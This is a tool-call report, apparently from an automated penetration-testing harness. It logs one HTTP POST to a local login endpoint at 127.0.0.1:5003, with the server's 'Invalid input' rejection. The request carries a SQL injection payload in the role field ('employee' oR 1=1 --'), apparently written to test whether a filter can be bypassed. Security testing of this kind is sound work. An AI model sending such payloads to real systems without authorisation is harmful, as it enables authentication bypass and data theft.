# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-3
- **Identifier**: test_role_field_filter
- **Call ID**: 3JTmALGX6MEUwwH3wWrN9km8Eix

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
packet: |-
    POST /login HTTP/1.1
    Host: 127.0.0.1:5003
    Content-Type: application/x-www-form-urlencoded
    User-Agent: Mozilla/5.0

    username=emp&password=emppassword&role=employee'+oR+1%3D1+--
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:5003/login (https=false)
[info] request packet (200 bytes):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0
Content-Length: 60

username=emp&password=emppassword&role=employee'+oR+1%3D1+--
[info] remote 127.0.0.1:5003 is open
[info] dns: 93ns, connect: 148.012µs, server: 3.789336ms, total: 14.929863ms
[info] response: HTTP/1.1 200 OK (body size: 71)
[info] request packet [size:200] saved to /home/djx/yakit-projects/temp/http-request-3041600055.txt
[info] response packet [size:236] saved to /home/djx/yakit-projects/temp/http-response-685798355.txt
[info] response packet (236 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:01:28 GMT
Content-Type: application/json
Connection: close
Content-Length: 71

{
  "message": "Invalid input",
  "redirect": "",
  "success": false
}

``````````

## STDERR

(empty)
